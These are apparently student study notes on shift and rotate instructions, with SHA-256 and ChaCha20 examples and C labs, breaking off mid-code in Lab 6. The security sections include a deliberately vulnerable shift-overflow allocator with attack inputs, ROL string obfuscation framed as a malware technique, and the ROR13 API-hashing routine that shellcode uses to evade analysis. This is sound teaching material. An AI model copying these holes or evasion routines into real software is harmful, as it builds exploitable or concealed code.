# Shift Instructions in Computer Architecture

### Comprehensive Notes — Cybersecurity Student Edition

> **Course:** Computer Architecture | **Department:** Cybersecurity
> **Source:** Gate Smashers Lecture Transcript — "Shift Instructions"
> **Perspective:** Theory + Security Implications + Practical Lab Exercises

---

## Table of Contents

1. [Introduction — Shift Instructions Overview](#1-introduction--shift-instructions-overview)
2. [Logical Shift Left (LSL / SHL)](#2-logical-shift-left-lsl--shl)
3. [Logical Shift Right (LSR / SHR)](#3-logical-shift-right-lsr--shr)
4. [Arithmetic Shift Right (ASR / SAR)](#4-arithmetic-shift-right-asr--sar)
5. [Arithmetic Shift Left (ASL / SAL)](#5-arithmetic-shift-left-asl--sal)
6. [Rotate Right (ROR)](#6-rotate-right-ror)
7. [Rotate Left (ROL)](#7-rotate-left-rol)
8. [Rotate Right Through Carry (RCR)](#8-rotate-right-through-carry-rcr)
9. [Rotate Left Through Carry (RCL)](#9-rotate-left-through-carry-rcl)
10. [Instruction Format for Shift Operations](#10-instruction-format-for-shift-operations)
11. [Shift Operations Summary Table](#11-shift-operations-summary-table)
12. [Cybersecurity Perspective: Shifts in Crypto and Attacks](#12-cybersecurity-perspective-shifts-in-crypto-and-attacks)
13. [Attack Techniques Using Shift Instructions](#13-attack-techniques-using-shift-instructions)
14. [Practical Lab Exercises](#14-practical-lab-exercises)
15. [Metasploitable2 Correlation](#15-metasploitable2-correlation)
16. [Web Application Parallels](#16-web-application-parallels)
17. [Tools Reference](#17-tools-reference)
18. [Quick Reference Summary](#18-quick-reference-summary)

---

## 1. Introduction — Shift Instructions Overview

Shift instructions move bits left or right within a register. They are the third pillar of data manipulation instructions.

```
Data Manipulation Instructions
├── Arithmetic Instructions     (lecture 3)
├── Logical Instructions        (lecture 4)
└── Shift Instructions          ← THIS LECTURE
    ├── Logical Shift Left     (SHL / LSL)
    ├── Logical Shift Right    (SHR / LSR)
    ├── Arithmetic Shift Right (SAR / ASR)
    ├── Arithmetic Shift Left  (SAL / ASL)  ← same as SHL
    ├── Rotate Right           (ROR)
    ├── Rotate Left            (ROL)
    ├── Rotate Right through Carry (RCR)
    └── Rotate Left through Carry  (RCL)
```

### Why Shift Instructions Exist

| Purpose                             | How shifts help                        |
| ----------------------------------- | -------------------------------------- |
| Fast multiply/divide by powers of 2 | SHL n = ×2ⁿ, SHR n = ÷2ⁿ               |
| Bit field extraction                | Shift + AND mask to isolate bits       |
| Cryptographic mixing                | ROL/ROR used in SHA, AES, ChaCha20     |
| Serial-to-parallel conversion       | Shift bits in one at a time            |
| CRC computation                     | Rotate through carry for checksum      |
| Compression algorithms              | Huffman encoding uses bit-level shifts |

---

## 2. Logical Shift Left (LSL / SHL)

### What It Does

Shifts all bits one position to the left. The MSB falls out (into the Carry Flag). A `0` is inserted at the LSB position.

```
8-bit register before:  [ 0 | 0 | 0 | 0 | 1 | 0 | 1 | 0 ]
                          ^                               ^
                         MSB                            LSB

After SHL 1:
  MSB (0) → exits into Carry Flag (CF)
  Remaining bits shift left one position
  LSB position ← filled with 0

After:  [ 0 | 0 | 0 | 1 | 0 | 1 | 0 | 0 ]
                                          ^
                                    new 0 inserted here

CF = 0  (the bit that fell out)
```

### Step-by-Step Visual (from the lecture)

```
Initial:   0  0  0  0  1  0  1  0     = 0x0A = 10 (decimal)
            │  │  │  │  │  │  │  │
            ▼  ▼  ▼  ▼  ▼  ▼  ▼  │←0
CF ← [0] [ 0  0  0  1  0  1  0  0]   = 0x14 = 20 (decimal)
```

### Key Property: Multiplication by 2

```
SHL 1 = multiply by 2¹  = ×2
SHL 2 = multiply by 2²  = ×4
SHL n = multiply by 2ⁿ

Example:
  10 in binary  = 0000 1010
  SHL 1         = 0001 0100 = 20 ✓ (10 × 2)
  SHL 2         = 0010 1000 = 40 ✓ (10 × 4)
  SHL 3         = 0101 0000 = 80 ✓ (10 × 8)
```

**Why faster than MUL?** SHL takes 1 clock cycle. MUL takes 3–10+ cycles. Compilers automatically replace `x * 2` with `SHL x, 1`.

### Assembly

```asm
SHL EAX, 1        ; EAX = EAX × 2
SHL EAX, 4        ; EAX = EAX × 16 (shift left 4 positions)
SHL EAX, CL       ; EAX shifted left by count in CL register
SHL BYTE [mem], 1 ; shift byte in memory
```

---

## 3. Logical Shift Right (LSR / SHR)

### What It Does

Shifts all bits one position to the right. The LSB falls out (into CF). A `0` is inserted at the MSB position.

```
8-bit register before:  [ 0 | 0 | 0 | 0 | 1 | 0 | 1 | 0 ]

After SHR 1:
  LSB (0) → exits into Carry Flag (CF)
  Remaining bits shift right
  MSB position ← filled with 0

After:  [ 0 | 0 | 0 | 0 | 0 | 1 | 0 | 1 ]
          ^
    new 0 inserted here

CF = 0  (the bit that fell out)
```

### Step-by-Step Visual (from the lecture)

```
Initial:   0  0  0  0  1  0  1  0     = 0x0A = 10 (decimal)
            │  │  │  │  │  │  │  │
        0→ ▼  │  │  │  │  │  │  │
          [ 0  0  0  0  0  1  0  1]   = 0x05 = 5 (decimal)    CF ← [0]
```

### Key Property: Division by 2 (unsigned)

```
SHR 1 = divide by 2¹  = ÷2
SHR 2 = divide by 2²  = ÷4
SHR n = divide by 2ⁿ

Example:
  10 in binary  = 0000 1010
  SHR 1         = 0000 0101 = 5 ✓ (10 ÷ 2)

⚠️  IMPORTANT: SHR is UNSIGNED division.
    The MSB is filled with 0 regardless of sign.
    For signed division by 2, use SAR (see next section).
```

### Assembly

```asm
SHR EAX, 1        ; EAX = EAX / 2 (unsigned)
SHR EAX, 3        ; EAX = EAX / 8
SHR EAX, CL       ; count from CL register
```

---

## 4. Arithmetic Shift Right (ASR / SAR)

### The Problem with SHR on Signed Numbers

```
SHR treats MSB as data and fills with 0:
  -10 in 8-bit two's complement = 1111 0110
  SHR 1 → 0111 1011 = +123 ← WRONG! (-10 / 2 should be -5)

SAR preserves the sign by copying the MSB:
  -10 = 1111 0110
  SAR 1 → 1111 1011 = -5 ✓ (sign bit copied, not zeroed)
```

### What SAR Does

Shifts right, but **copies the sign bit (MSB)** into the vacated MSB position instead of inserting 0.

```
8-bit register: [ 1 | 0 | 1 | 0 | 0 | 1 | 1 | 0 ]
                  ^
              Sign bit (1 = negative number)

After SAR 1:
  LSB (0) → CF
  All bits shift right
  MSB ← COPY of original MSB (sign extension)

Result: [ 1 | 1 | 0 | 1 | 0 | 0 | 1 | 1 ]
          ^^^
      sign bit COPIED here (not zeroed like SHR)
```

### Step-by-Step from the Lecture (two shifts)

```
Data:    1  0  1  0  0  1  1  1    (= -89 in signed 8-bit)

SAR 1:   1  1  0  1  0  0  1  1    CF←[1]
         ^
    sign copied here

SAR 1 again:
         1  1  1  0  1  0  0  1    CF←[1]
         ^
    sign copied again

Each SAR 1 divides the signed value by 2,
preserving the negative sign throughout.
```

### Assembly

```asm
SAR EAX, 1        ; EAX = EAX / 2 (signed, sign preserved)
SAR EAX, 3        ; EAX = EAX / 8 (signed)
SAR EAX, CL       ; count from CL
```

### SAR vs SHR Comparison

```
Value: -10 (= 0xF6 in 8-bit two's complement)

SHR 1: 0111 1011 = +123  ← WRONG for signed numbers
SAR 1: 1111 1011 = -5    ← CORRECT signed division by 2
```

---

## 5. Arithmetic Shift Left (ASL / SAL)

### Key Insight from the Lecture

**ASL and SHL are IDENTICAL operations.** There is no difference.

```
Both:
  - Shift all bits left
  - MSB exits into CF
  - Fill LSB with 0
  - Effect: multiplication by 2

Why are they the same?
  Sign is in the MSB, and left shift pushes MSB OUT anyway.
  There's nothing to "preserve" when shifting left.
  The sign of the result is determined by the NEW MSB after shifting.

Rule to remember:
  Arithmetic RIGHT: SAR ≠ SHR  (sign matters — use SAR for signed!)
  Arithmetic LEFT:  SAL = SHL  (identical — only one needed)
```

### Assembly

```asm
SAL EAX, 1        ; identical to SHL EAX, 1
; Most assemblers treat SAL and SHL as the same opcode (0xD0/0xD1/0xC1)
```

---

## 6. Rotate Right (ROR)

### What It Does

Like SHR, but the **bit that falls out of the LSB wraps around into the MSB** instead of being discarded.

```
No bits are lost — they wrap around!

Before ROR 1: [ 0 | 0 | 0 | 0 | 1 | 0 | 1 | 0 ]
                                                ^
                                               LSB (0) — in SHR this is discarded

After ROR 1:  [ 0 | 0 | 0 | 0 | 0 | 1 | 0 | 1 ]
               ^
          LSB (0) wrapped around to MSB position

CF = 0  (the bit that rotated)
```

### Visual from the Lecture

```
Initial:  [1][0][1][0][0][1][0][1]
               │  │  │  │  │  │  │
           ┌───┘  │  │  │  │  │  │
           │  ┌───┘  │  │  │  │  │
           │  │  ┌───┘  │  │  │  │
           │  │  │  ┌───┘  │  │  │
           │  │  │  │  ┌───┘  │  │
           │  │  │  │  │  ┌───┘  │
           │  │  │  │  │  │  ┌───┘
           │  │  │  │  │  │  │
           ▼  ▼  ▼  ▼  ▼  ▼  ▼  ▲
After ROR: [1][1][0][1][0][0][1][0]
                                 ^
                      LSB (1) wrapped to MSB (leftmost position)
```

### Key Property

```
After 8 RORs on an 8-bit register:  identical to original value!
After n RORs on n-bit register: back to start

This cyclic property is used in cryptographic permutations.
```

### Assembly

```asm
ROR EAX, 1        ; rotate EAX right by 1
ROR EAX, 8        ; rotate right by 8 (byte swap within dword)
ROR EAX, CL       ; count from CL
```

---

## 7. Rotate Left (ROL)

### What It Does

Like SHL, but the **bit that exits the MSB wraps around into the LSB**.

```
Before ROL 1: [ 1 | 0 | 1 | 0 | 0 | 1 | 0 | 1 ]
               ^
              MSB (1) — in SHL this is discarded

After ROL 1:  [ 0 | 1 | 0 | 0 | 1 | 0 | 1 | 1 ]
                                               ^
                                MSB (1) wrapped around to LSB!
```

### Key Properties

```
ROL + ROR are inverses:  ROL 1 followed by ROR 1 = original value
ROL n = ROR (register_width - n) on same register width

These inverses are used in cryptographic key scheduling
(encrypt with one direction, decrypt with the other)
```

### Assembly

```asm
ROL EAX, 1        ; rotate EAX left by 1
ROL EAX, CL       ; count from CL
```

---

## 8. Rotate Right Through Carry (RCR)

### What It Does

Like ROR, but the **Carry Flag (CF) acts as an extra bit**, making it a 9-bit (or 33-bit for 32-bit register) rotation.

```
9-bit rotation system:
  [CF] [bit7] [bit6] [bit5] [bit4] [bit3] [bit2] [bit1] [bit0]

Before RCR 1:
  CF=1   Data: [ 1 | 0 | 0 | 1 | 0 | 1 | 1 | 0 ]
               MSB                            LSB

Rotation:
  LSB (0) → CF
  Old CF (1) → MSB

After RCR 1:
  CF=0   Data: [ 1 | 1 | 0 | 0 | 1 | 0 | 1 | 1 ]
               ^
           Old CF (1) came here
```

### Step-by-Step Visual from Lecture

```
Initial state:
  CF=[1]   Register=[1 0 0 1 0 1 1 0]

After RCR 1:
  LSB (0) → CF = 0
  Old CF (1) → MSB

  CF=[0]   Register=[1 1 0 0 1 0 1 1]
                      ^
                old CF inserted here

Effect: It's like rotating a 9-bit value
        [CF + 8 data bits] as one unit
```

### Why Through-Carry Rotations Exist

```
Use case: Rotating a value LARGER than the register width

Example: Rotate a 16-bit value using two 8-bit RCR operations

High byte: [H7 H6 H5 H4 H3 H2 H1 H0]
Low byte:  [L7 L6 L5 L4 L3 L2 L1 L0]

RCR low_byte, 1:  L0 → CF, old CF → L7
RCR high_byte, 1: H0 → CF, old CF (=L0) → H7

Result: 16-bit value rotated right by 1!
The carry flag acts as the bridge between bytes.
```

### Assembly

```asm
RCR EAX, 1        ; rotate EAX right through CF by 1
RCR BYTE [mem], 1 ; rotate memory byte through CF
```

---

## 9. Rotate Left Through Carry (RCL)

### What It Does

Like ROL but the CF participates as an extra bit:

```
Before RCL 1:
  CF=0   Data: [ 0 | 1 | 0 | 1 | 0 | 0 | 1 | 0 ]

MSB (0) → CF = 0
Old CF (0) → LSB

After RCL 1:
  CF=0   Data: [ 1 | 0 | 1 | 0 | 0 | 1 | 0 | 0 ]
                                               ^
                                       old CF inserted here
```

### Lecture's Verification (shift then unshift)

```
From the lecture: If you RCR first then RCL, you get the original back.

Start:     CF=1  [1 0 0 1 0 1 1 0]

After RCR: CF=0  [1 1 0 0 1 0 1 1]   (LSB=0→CF, old CF=1→MSB)

After RCL: CF=1  [1 0 0 1 0 1 1 0]   (MSB=1→CF, old CF=0→LSB)

Result = original! ✓
```

---

## 10. Instruction Format for Shift Operations

The lecture highlights that shift instructions have a special format with an extra COUNT field:

```
Standard instruction format:
┌─────────────┬──────────┬───────────┐
│ Addr. Mode  │  Opcode  │  Operand  │
└─────────────┴──────────┴───────────┘

Shift instruction format:
┌─────────────┬──────────┬───────────┬───────────┬───────────┐
│ Addr. Mode  │  Opcode  │ Shift Type│   Count   │  Operand  │
└─────────────┴──────────┴───────────┴───────────┴───────────┘
                              ^             ^
                     SHL/SHR/SAR/      How many positions
                     ROL/ROR/RCL/RCR   to shift (1-31 in x86)

In x86, count can be:
  - Immediate: SHL EAX, 4  (shift by 4)
  - CL register: SHL EAX, CL  (shift by value in CL)
  Note: x86 limits count to 5 bits (0-31 for 32-bit) or 6 bits (0-63 for 64-bit)
```

---

## 11. Shift Operations Summary Table

```
Operation  | Direction | Fill vacancy | CF gets    | Bits lost? | Effect
───────────|────────── |──────────────|────────────|────────────|──────────────
SHL (LSL)  | Left      | 0 at LSB    | Old MSB    | MSB lost   | ×2ⁿ (unsigned)
SHR (LSR)  | Right     | 0 at MSB    | Old LSB    | LSB lost   | ÷2ⁿ (unsigned)
SAR (ASR)  | Right     | Copy MSB    | Old LSB    | LSB lost   | ÷2ⁿ (signed)
SAL (ASL)  | Left      | 0 at LSB    | Old MSB    | MSB lost   | Same as SHL
ROL        | Left      | LSB←old MSB | Old MSB    | None       | Cyclic rotation
ROR        | Right     | MSB←old LSB | Old LSB    | None       | Cyclic rotation
RCL        | Left      | LSB←old CF  | Old MSB    | None       | 9/33/65-bit rotate
RCR        | Right     | MSB←old CF  | Old LSB    | None       | 9/33/65-bit rotate
```

---

## 12. Cybersecurity Perspective: Shifts in Crypto and Attacks

> 🔐 **Core Insight:** Shift and rotate operations are in EVERY major cryptographic algorithm. SHA-256, AES, ChaCha20, MD5, RC4 — all of them use SHL, SHR, ROL, ROR as core mixing operations. Understanding shifts means understanding the hardware primitives that cryptography runs on.

### Shifts in Real Cryptographic Algorithms

```
SHA-256 uses:
  ROTR(x, n) = ROR(x, n)
  Σ0(a) = ROTR(a,2)  XOR ROTR(a,13) XOR ROTR(a,22)
  Σ1(e) = ROTR(e,6)  XOR ROTR(e,11) XOR ROTR(e,25)
  σ0(x) = ROTR(x,7)  XOR ROTR(x,18) XOR SHR(x,3)
  σ1(x) = ROTR(x,17) XOR ROTR(x,19) XOR SHR(x,10)

ChaCha20 uses (the "quarter round"):
  a += b; d ^= a; d = ROL(d, 16)
  c += d; b ^= c; b = ROL(b, 12)
  a += b; d ^= a; d = ROL(d, 8)
  c += d; b ^= c; b = ROL(b, 7)

AES MixColumns uses shifts in GF(2^8) arithmetic

MD5 uses: a = b + ROL(a + F(b,c,d) + M[i] + K[i], s[i])
```

### Security Relevance Map

```
Shift Operation  → Security Context
────────────────────────────────────────────────────────────
SHL / SHR        → Fast multiplication in crypto, integer overflow via shift
SAR              → Signed arithmetic; signed/unsigned confusion vulnerabilities
ROL / ROR        → Cryptographic mixing (SHA, ChaCha20, MD5); obfuscation
RCL / RCR        → Multi-word arithmetic; CRC computation
SHL overflow     → If shifted too far, bits lost → data corruption / exploit
Shift by 0       → No-op; sometimes used as timing equalizer in constant-time code
Shift by ≥32     → Undefined behavior in C! Major vulnerability source
```

---

## 13. Attack Techniques Using Shift Instructions

### 13.1 Shift-Based Integer Overflow

```c
// VULNERABLE: shift amount from user input
unsigned int allocate(unsigned int size, unsigned int align_bits) {
    // align_bits controls alignment — e.g., align_bits=3 means 8-byte alignment
    unsigned int aligned_size = size << align_bits;   // ← OVERFLOW!
    return malloc(aligned_size);
}

// Attack: size=0x20000000, align_bits=4
// 0x20000000 << 4 = 0x200000000 → truncated to 32-bit = 0x00000000
// malloc(0) returns a tiny allocation, but the program writes size=0x20000000 bytes!
// → heap overflow
```

### 13.2 Undefined Behavior — Shift by >= Register Width

```c
// UNDEFINED BEHAVIOR in C — shift by >= 32 on a 32-bit integer:
int x = 1;
int y = x << 32;   // Undefined! x86 hardware masks count to 5 bits → count=0 → no shift
                    // But compiler may optimize assuming this is 0 or ANY value

// Real-world bug: CVE-2014-1545 (Mozilla)
// Shift by variable amount that could be >= 32
// UBSan catches this:
//   runtime error: shift exponent 32 is too large for 32-bit type 'int'

// Safe version:
if (shift_amount < 32) y = x << shift_amount;
else y = 0;
```

### 13.3 Signed Shift Confusion (SAR vs SHR)

```c
// Mixing up signed/unsigned shift:
int x = -1;         // 0xFFFFFFFF

int  a = x >> 1;   // SAR: a = -1    (sign extended: 0xFFFFFFFF → 0xFFFFFFFF)
                   //                 (arithmetic right shift preserves sign)

// In C, right shift of SIGNED negative is IMPLEMENTATION DEFINED!
// On most x86 compilers: SAR (arithmetic) — but NOT guaranteed by C standard!

unsigned int b = (unsigned int)x >> 1;  // SHR: b = 0x7FFFFFFF (2147483647)

// Security bug: code assumes SAR behavior but compiler uses SHR
// length check: if (len >> 1 < MAX) ... might behave differently for negative len
```

### 13.4 Malware Obfuscation with Rotates

Malware uses ROL/ROR to obfuscate strings and code:

```c
// Simple ROL-based string obfuscation:
char obfuscated[] = { /* ROL'd bytes of "cmd.exe" */ };

// Runtime decoder:
for (int i = 0; i < len; i++) {
    // ROL byte by 3 bits
    obfuscated[i] = (obfuscated[i] << 3) | (obfuscated[i] >> 5);
}
// Now obfuscated[] contains the plaintext string

// In assembly — tight obfuscation loop:
; for each byte:
    rol byte [esi], 3    ; rotate left by 3
    inc esi
    loop decode
```

### 13.5 Hash Length Extension Attack (Shift-based Hash Internals)

SHA-1 and MD5 use shifts and rotates in their compression functions. Understanding this enables hash length extension attacks:

```
SHA-1 compression function (excerpt):
  For t = 0 to 19:
    TEMP = ROL(A, 5) + f(B,C,D) + E + W[t] + K[0]
    E = D; D = C; C = ROL(B, 30); B = A; A = TEMP

Attack: If you know SHA1(secret + message), you can compute
SHA1(secret + message + padding + extension) without knowing secret.
Why? Because SHA1's internal state after processing "secret + message"
is the same as the starting state for the next block.

Tools: hashpump, hash_extender
```

### 13.6 Timing Side Channel on Variable-Count Shifts

On some CPUs, `SHL EAX, CL` where CL is secret-dependent takes variable time:

```
Scenario: AES key schedule uses variable shifts based on key bits
          If shift time varies with key bit value → timing leak

Constant-time defense: Use lookup tables or mask CL to always same count
```

### 13.7 ROTR / ROTL in Shellcode Hashing (API Resolution)

Windows shellcode often uses a ROL-based hash to find API addresses without importing them:

```c
// Classic shellcode hash function — ROL 13 XOR:
unsigned int ror13_hash(const char *name) {
    unsigned int hash = 0;
    while (*name) {
        // ROR by 13 (or ROL by 19 — equivalent on 32-bit)
        hash = (hash >> 13) | (hash << (32 - 13));
        hash += (unsigned char)*name++;
    }
    return hash;
}

// "LoadLibraryA" → 0x0726774C (well-known hash in shellcode)
// "GetProcAddress" → 0x7C0DFCAA

// Shellcode uses this to find functions without an import table
// → evades static analysis that looks for API names
```

---

## 14. Practical Lab Exercises

### Lab 1: Observing Shift Instructions and Flags in GDB

```bash
cat > shift_demo.c << 'EOF'
#include <stdio.h>
#include <stdint.h>

void print_binary(uint8_t n) {
    for (int i = 7; i >= 0; i--)
        printf("%d", (n >> i) & 1);
}

int main() {
    uint8_t val = 0b00001010;  // 10

    printf("=== Logical Shifts ===\n");
    printf("Initial:  "); print_binary(val); printf(" = %d\n", val);

    uint8_t shl1 = val << 1;
    printf("SHL 1:    "); print_binary(shl1); printf(" = %d (×2)\n", shl1);

    uint8_t shl2 = val << 2;
    printf("SHL 2:    "); print_binary(shl2); printf(" = %d (×4)\n", shl2);

    uint8_t shr1 = val >> 1;
    printf("SHR 1:    "); print_binary(shr1); printf(" = %d (÷2)\n", shr1);

    printf("\n=== Signed Arithmetic Shift ===\n");
    int8_t sval = -10;   // 0b11110110
    printf("Initial (signed -10): "); print_binary((uint8_t)sval); printf(" = %d\n", sval);

    int8_t sar1 = sval >> 1;   // C standard: implementation-defined, but SAR on x86
    printf("SAR 1:    "); print_binary((uint8_t)sar1); printf(" = %d (÷2 signed)\n", sar1);

    printf("\n=== Rotate Operations (simulated) ===\n");
    uint8_t r = 0b10110101;
    printf("Initial:  "); print_binary(r); printf(" = 0x%02X\n", r);

    // Simulate ROL by 1
    uint8_t rol1 = (r << 1) | (r >> 7);
    printf("ROL 1:    "); print_binary(rol1); printf(" = 0x%02X\n", rol1);

    // Simulate ROR by 1
    uint8_t ror1 = (r >> 1) | (r << 7);
    printf("ROR 1:    "); print_binary(ror1); printf(" = 0x%02X\n", ror1);

    // Verify ROL + ROR = identity
    printf("ROL then ROR: "); print_binary((uint8_t)((rol1 >> 1) | (rol1 << 7)));
    printf(" (should equal initial)\n");

    printf("\n=== Fast Multiply/Divide via Shifts ===\n");
    int x = 7;
    printf("%d × 8 = %d (via SHL 3: %d)\n", x, x*8, x<<3);
    printf("%d × 12 = %d (via (x<<3) + (x<<2): %d)\n", x, x*12, (x<<3)+(x<<2));
    printf("128 ÷ 16 = %d (via SHR 4: %d)\n", 128, 128>>4);

    return 0;
}
EOF

gcc -g -o shift_demo shift_demo.c
./shift_demo

# In GDB, see the actual assembly instructions:
gdb ./shift_demo
(gdb) disassemble main
# Look for: shl, shr, sar, rol, ror instructions
(gdb) break main
(gdb) run
(gdb) stepi
(gdb) info registers eax eflags
# Watch CF (bit 0 of EFLAGS) change after each shift
```

---

### Lab 2: Implementing SHA-256 Round Constants with Shifts

```bash
cat > sha_shifts.c << 'EOF'
#include <stdio.h>
#include <stdint.h>

// SHA-256 uses these rotate/shift operations:
#define ROTR(x, n)  (((x) >> (n)) | ((x) << (32 - (n))))
#define SHR(x, n)   ((x) >> (n))

// SHA-256 sigma functions (use shifts and rotates):
#define sigma0(x) (ROTR(x, 7)  ^ ROTR(x, 18) ^ SHR(x, 3))
#define sigma1(x) (ROTR(x, 17) ^ ROTR(x, 19) ^ SHR(x, 10))
#define Sigma0(x) (ROTR(x, 2)  ^ ROTR(x, 13) ^ ROTR(x, 22))
#define Sigma1(x) (ROTR(x, 6)  ^ ROTR(x, 11) ^ ROTR(x, 25))

void show_bits(uint32_t n) {
    for (int i = 31; i >= 0; i--) {
        printf("%d", (n >> i) & 1);
        if (i % 8 == 0 && i > 0) printf(" ");
    }
}

int main() {
    uint32_t test = 0xABCD1234;

    printf("=== SHA-256 Shift/Rotate Operations Demo ===\n");
    printf("Input:    0x%08X\n", test);
    printf("Binary:   "); show_bits(test); printf("\n\n");

    printf("ROTR(x,7):  0x%08X\n", ROTR(test, 7));
    printf("ROTR(x,18): 0x%08X\n", ROTR(test, 18));
    printf("SHR(x,3):   0x%08X\n", SHR(test, 3));

    printf("\nsigma0(x) = ROTR(7) XOR ROTR(18) XOR SHR(3):\n");
    printf("          = 0x%08X XOR 0x%08X XOR 0x%08X\n",
           ROTR(test,7), ROTR(test,18), SHR(test,3));
    printf("          = 0x%08X\n", sigma0(test));

    printf("\nSigma0(x) = ROTR(2) XOR ROTR(13) XOR ROTR(22):\n");
    printf("          = 0x%08X\n", Sigma0(test));

    printf("\n=== Why Rotate Instead of Shift? ===\n");
    printf("SHR loses bits (irreversible) — good for mixing\n");
    printf("ROTR preserves all bits (reversible) — cycles through all positions\n");
    printf("Combined: diffusion without loss\n");

    return 0;
}
EOF

gcc -o sha_shifts sha_shifts.c
./sha_shifts
```

---

### Lab 3: ROL-Based String Obfuscation (Malware Technique)

```bash
cat > rol_obfuscate.c << 'EOF'
#include <stdio.h>
#include <string.h>
#include <stdint.h>

uint8_t rol8(uint8_t val, int n) {
    n &= 7;  // keep n in 0-7 range
    return (val << n) | (val >> (8 - n));
}

uint8_t ror8(uint8_t val, int n) {
    n &= 7;
    return (val >> n) | (val << (8 - n));
}

void obfuscate(char *str, int key_rot) {
    for (int i = 0; str[i]; i++)
        str[i] = rol8((uint8_t)str[i], key_rot);
}

void deobfuscate(char *str, int key_rot) {
    for (int i = 0; str[i]; i++)
        str[i] = ror8((uint8_t)str[i], key_rot);
}

void hex_dump(const char *label, const char *data) {
    printf("%s: ", label);
    for (int i = 0; data[i]; i++) printf("%02X ", (uint8_t)data[i]);
    printf("\n");
}

int main() {
    char secret[] = "password123";
    int rotation = 3;

    printf("=== ROL-Based String Obfuscation ===\n");
    printf("Original:     %s\n", secret);
    hex_dump("Hex original", secret);

    obfuscate(secret, rotation);
    printf("\nAfter ROL %d: ", rotation);
    for (int i = 0; secret[i]; i++)
        printf("%c", (secret[i] >= 32 && secret[i] < 127) ? secret[i] : '.');
    printf("\n");
    hex_dump("Hex obfusc.", secret);

    deobfuscate(secret, rotation);
    printf("\nDeobfuscated: %s\n", secret);

    printf("\n=== API Hash (ROL-13 XOR pattern used in shellcode) ===\n");
    const char *api_name = "LoadLibraryA";
    uint32_t hash = 0;
    for (int i = 0; api_name[i]; i++) {
        hash = ((hash >> 13) | (hash << 19));  // ROR 13
        hash += (uint8_t)api_name[i];
    }
    printf("ROR13 hash of '%s': 0x%08X\n", api_name, hash);
    printf("(Shellcode uses this to find API without import table)\n");

    return 0;
}
EOF

gcc -o rol_obfuscate rol_obfuscate.c
./rol_obfuscate
```

---

### Lab 4: Detecting Shift-Based Obfuscation in Binaries

```bash
# Look for shift/rotate patterns in binaries (malware analysis technique)

# 1. Disassemble and search for rotation patterns
objdump -d /bin/ls | grep -E "\brol\b|\bror\b|\brcl\b|\brcr\b"

# 2. Create a small program with ROL obfuscation and analyze it
cat > test_obf.c << 'EOF'
#include <stdio.h>
int main() {
    char buf[] = {0x6f, 0x61, 0x74, 0x73, 0x77, 0x73, 0x61, 0x70, 0x00};
    for (int i = 0; buf[i]; i++)
        buf[i] = (buf[i] >> 3) | (buf[i] << 5);  // ROR 3
    puts(buf);
    return 0;
}
EOF

gcc -o test_obf test_obf.c
./test_obf   # What does it print?

# Now analyze it:
objdump -d test_obf | grep -A 20 "<main>:"
# Look for: shr, or, shl patterns that implement ROR

# Binwalk entropy analysis (high entropy = likely obfuscated/encrypted section)
binwalk -E test_obf 2>/dev/null || echo "Install: sudo apt install binwalk"

# 3. strings to check what's visible vs hidden
strings test_obf
# Original string should NOT appear (it's ROR-obfuscated)
```

---

### Lab 5: Fast Bit Manipulation Using Shifts

```bash
cat > bit_tricks.c << 'EOF'
#include <stdio.h>
#include <stdint.h>
#include <time.h>

// Fast operations using shifts (used in exploit development and crypto):

// Get n-th bit
#define GET_BIT(x, n)    (((x) >> (n)) & 1)

// Set n-th bit
#define SET_BIT(x, n)    ((x) | (1 << (n)))

// Clear n-th bit
#define CLEAR_BIT(x, n)  ((x) & ~(1 << (n)))

// Extract bits [high:low] from value
#define EXTRACT_BITS(x, low, high) (((x) >> (low)) & ((1 << ((high)-(low)+1)) - 1))

// Check if power of 2 (using shift)
#define IS_POWER_OF_2(x) ((x) != 0 && ((x) & ((x)-1)) == 0)

// Round up to next power of 2
uint32_t next_power_of_2(uint32_t x) {
    x--;
    x |= x >> 1;
    x |= x >> 2;
    x |= x >> 4;
    x |= x >> 8;
    x |= x >> 16;
    return x + 1;
}

// Count set bits (popcount without builtin)
int popcount(uint32_t x) {
    int count = 0;
    while (x) { count += x & 1; x >>= 1; }
    return count;
}

int main() {
    uint32_t val = 0b10110101;
    printf("Value: 0x%02X = %d\n\n", val, val);

    printf("=== Bit Extraction ===\n");
    for (int i = 0; i < 8; i++)
        printf("  Bit %d: %d\n", i, GET_BIT(val, i));

    printf("\nBits [5:3] = %d\n", EXTRACT_BITS(val, 3, 5));

    printf("\n=== Power of 2 Check ===\n");
    uint32_t tests[] = {1, 2, 3, 4, 7, 8, 16, 100, 128};
    for (int i = 0; i < 9; i++)
        printf("  %3d: %s\n", tests[i], IS_POWER_OF_2(tests[i]) ? "power of 2" : "not power of 2");

    printf("\n=== Next Power of 2 ===\n");
    for (int i = 1; i <= 9; i++)
        printf("  %d → %d\n", i, next_power_of_2(i));

    printf("\n=== Popcount (set bits) ===\n");
    printf("  0xFF:       %d bits set\n", popcount(0xFF));
    printf("  0xA5:       %d bits set\n", popcount(0xA5));
    printf("  0x00000000: %d bits set\n", popcount(0));

    return 0;
}
EOF

gcc -O2 -o bit_tricks bit_tricks.c
./bit_tricks
```

---

### Lab 6: Shift-Based Vulnerability Demo (Shift Overflow)

```bash
cat > shift_vuln.c << 'EOF'
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

// Vulnerable: user controls shift amount
void process(uint32_t value, uint32_t shift_amount, uint32_t *output_buf) {
    printf("[*] Shifting 0x%08X left by %u\n", value, shift_amount);

    // VULNERABLE: no check on shift_amount
    // In C, shifting by >= 32 on 32-bit int is UNDEFINED BEHAVIOR
    uint32_t result = value << shift_amount;
    printf("[*] Result: 0x%08X\n", result);
    *output_buf = result;
}

// Secure version
void process_safe(uint32_t value, uint32_t shift_amount, uint32_t *output_buf) {
    if (shift_amount >= 32) {
        printf("[-] Shift amount %u invalid (must be < 32)\n", shift_amount);
        *output_buf = 0;
        return;
    }
    *output_buf = value << shift_amount;
}

int main() {
    uint32_t result;

    printf("=== Normal use ===\n");
    process(0x00000001, 4, &result);
    printf("Expected: 0x%08X\n", 1 << 4);

    printf("\n=== Overflow attempt (shift by 32) ===\n");
    process(0x00000001, 32, &result);
    printf("Result: 0x%08X (undefined behavior!)\n", result);

    printf("\n=== Overflow attempt (shift by 31 vs 32 on signed) ===\n");
    int32_t signed_val = 1;
    printf("(int32_t)1 << 31 = %d (undefined in C for signed!)\n", signed_val << 31);
    printf("Safe: (uint32_t)1 << 31 = 0x%08X\n", (uint32_t)1 << 31);

    printf("\n=== Allocation size overflow via shift ===\n");
    uint32_t count = 0x20000000;   // 2^29
    uint32_t element_size_bits = 4; // shift left by 4 = multiply by 16
